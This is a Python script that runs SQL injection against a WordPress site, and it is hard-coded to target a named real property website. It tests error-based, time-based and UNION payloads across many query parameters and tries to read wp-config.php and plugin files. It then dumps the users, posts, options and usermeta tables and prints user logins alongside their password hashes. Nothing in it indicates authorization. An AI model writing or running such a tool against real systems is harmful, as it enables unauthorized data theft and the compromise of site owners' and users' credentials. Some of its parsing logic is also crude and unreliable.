#!/usr/bin/env python3
"""
Extract WordPress Database via SQL Injection
"""

import requests
import json
import time
import hashlib
import re
from urllib.parse import quote_plus

class WordPressSQLInjection:
    def __init__(self, base_url):
        self.base_url = base_url
        self.session = requests.Session()
        self.table_prefix = 'wp_'
        self.database = {}
        
    def detect_injection_points(self):
        """Find potential SQL injection points"""
        
        injection_points = []
        
        # Check common injection points
        test_payloads = [
            "' OR '1'='1",
            "' AND SLEEP(5)-- -",
            "1' OR 1=1-- -",
            "' UNION SELECT NULL-- -",
            "1' AND 1=1-- -",
            "1' AND 1=2-- -",
        ]
        
        # Test different parameters
        params_to_test = [
            ('s', 'search'),
            ('cat', 'category'),
            ('tag', 'tag'),
            ('author', 'author'),
            ('p', 'post'),
            ('page_id', 'page'),
            ('m', 'month'),
            ('w', 'week'),
            ('day', 'day'),
            ('hour', 'hour'),
            ('minute', 'minute'),
            ('second', 'second'),
            ('year', 'year'),
            ('monthnum', 'month'),
            ('order', 'order'),
            ('orderby', 'orderby'),
        ]
        
        for param, name in params_to_test:
            for payload in test_payloads:
                test_url = f"{self.base_url}?{param}={payload}"
                
                try:
                    start_time = time.time()
                    response = self.session.get(test_url, timeout=5)
                    elapsed_time = time.time() - start_time
                    
                    # Check for SQL errors
                    if 'sql' in response.text.lower() or 'mysql' in response.text.lower():
                        print(f"[!] Potential SQL injection in {param}: {test_url}")
                        injection_points.append({
                            'param': param,
                            'url': test_url,
                            'payload': payload,
                            'error': True
                        })
                    
                    # Time-based detection
                    if elapsed_time > 4:
                        print(f"[!] Time-based SQL injection in {param}: {test_url}")
                        injection_points.append({
                            'param': param,
                            'url': test_url,
                            'payload': payload,
                            'time_based': True
                        })
                        
                except Exception as e:
                    print(f"[-] Error testing {param}: {e}")
        
        return injection_points
    
    def extract_table_prefix(self):
        """Extract WordPress table prefix"""
        
        # Try to extract table prefix from various sources
        sources = [
            f"{self.base_url}/wp-config.php",
            f"{self.base_url}/wp-content/themes/listivo/functions.php",
            f"{self.base_url}/wp-content/plugins/listivo-core/classes/loader.php",
        ]
        
        for source in sources:
            try:
                response = self.session.get(source)
                if response.status_code == 200:
                    match = re.search(r"\$table_prefix\s*=\s*['\"]([^'\"]+)['\"]", response.text)
                    if match:
                        self.table_prefix = match.group(1)
                        print(f"[+] Table prefix: {self.table_prefix}")
                        return self.table_prefix
            except:
                pass
        
        # If not found, try common prefixes
        common_prefixes = ['wp_', 'wp2_', 'wordpress_', 'wp_']
        for prefix in common_prefixes:
            if self.test_table_exists(prefix):
                self.table_prefix = prefix
                break
        
        return self.table_prefix
    
    def test_table_exists(self, prefix):
        """Test if a table exists using SQL injection"""
        
        # Test using a simple UNION query
        test_url = f"{self.base_url}/?s=1' UNION SELECT 1 FROM {prefix}users-- -"
        
        try:
            response = self.session.get(test_url)
            if '1' in response.text:
                return True
        except:
            pass
        return False
    
    def extract_all_tables(self, injection_point):
        """Extract all table names"""
        
        tables = []
        
        # SQL query to get all tables
        query = f"SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()"
        
        # Different injection techniques
        techniques = [
            f"' UNION SELECT {query}-- -",
            f"1' UNION SELECT {query}-- -",
            f"') UNION SELECT {query}-- -",
            f"1') UNION SELECT {query}-- -",
        ]
        
        for technique in techniques:
            test_url = f"{self.base_url}?{injection_point['param']}={technique}"
            
            try:
                response = self.session.get(test_url)
                if response.status_code == 200:
                    # Try to extract table names from response
                    tables.extend(self.parse_tables_from_response(response.text))
                    if tables:
                        break
            except:
                pass
        
        return list(set(tables))
    
    def parse_tables_from_response(self, text):
        """Parse table names from response"""
        
        tables = []
        
        # Look for table names in the response
        patterns = [
            r"wp_(?:users|posts|comments|options|postmeta|usermeta)",
            r"\bwp_\w+\b",
        ]
        
        for pattern in patterns:
            matches = re.findall(pattern, text)
            tables.extend(matches)
        
        return tables
    
    def extract_table_data(self, table_name, injection_point):
        """Extract data from a specific table"""
        
        data = []
        
        # Get column names
        columns_query = f"SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='{table_name}'"
        
        # Extract columns
        columns_technique = f"' UNION SELECT {columns_query}-- -"
        test_url = f"{self.base_url}?{injection_point['param']}={columns_technique}"
        
        try:
            response = self.session.get(test_url)
            if response.status_code == 200:
                columns = self.parse_columns_from_response(response.text)
                
                if columns:
                    # Extract data row by row
                    for i in range(100):  # Limit to 100 rows
                        row_query = f"SELECT {','.join(columns)} FROM {table_name} LIMIT {i},1"
                        row_technique = f"' UNION SELECT {row_query}-- -"
                        row_url = f"{self.base_url}?{injection_point['param']}={row_technique}"
                        
                        row_response = self.session.get(row_url)
                        if row_response.status_code == 200:
                            row_data = self.parse_row_from_response(row_response.text, columns)
                            if row_data and any(row_data.values()):
                                data.append(row_data)
                            else:
                                break
        except Exception as e:
            print(f"[-] Error extracting from {table_name}: {e}")
        
        return data
    
    def parse_columns_from_response(self, text):
        """Parse column names from response"""
        
        # Look for column names
        patterns = [
            r"ID|user_login|user_pass|user_email|user_registered",
            r"post_title|post_content|post_status|post_date",
            r"comment_content|comment_author|comment_author_email",
            r"meta_key|meta_value",
            r"option_name|option_value",
        ]
        
        columns = []
        for pattern in patterns:
            matches = re.findall(pattern, text, re.IGNORECASE)
            columns.extend(matches)
        
        return list(set(columns))
    
    def parse_row_from_response(self, text, columns):
        """Parse row data from response"""
        
        row_data = {}
        
        for column in columns:
            # Look for column values in response
            patterns = [
                rf"{column}['\"]?\s*[:=>]\s*['\"]([^'\"]+)['\"]",
                rf"{column}\s*=\s*([^,\s]+)",
                rf"<[^>]+>{column}:?\s*([^<]+)</[^>]+>",
            ]
            
            for pattern in patterns:
                match = re.search(pattern, text, re.IGNORECASE)
                if match:
                    row_data[column] = match.group(1)
                    break
        
        return row_data

# Execute SQL injection extraction
extractor = WordPressSQLInjection("https://www.tysons.co.ke/properties")
injection_points = extractor.detect_injection_points()

if injection_points:
    print("[!] SQL Injection Points Found!")
    for point in injection_points:
        print(f"    - {point['url']}")
        
        # Extract table prefix
        prefix = extractor.extract_table_prefix()
        
        # Extract all tables
        tables = extractor.extract_all_tables(point)
        print(f"    Tables found: {len(tables)}")
        
        # Extract data from critical tables
        critical_tables = [f"{prefix}users", f"{prefix}posts", f"{prefix}options", f"{prefix}usermeta"]
        
        for table in critical_tables:
            if table in tables:
                data = extractor.extract_table_data(table, point)
                print(f"    Data from {table}: {len(data)} rows")
                
                if table == f"{prefix}users":
                    for user in data:
                        if 'user_login' in user and 'user_pass' in user:
                            print(f"    [!] User: {user['user_login']} -> {user['user_pass']}")
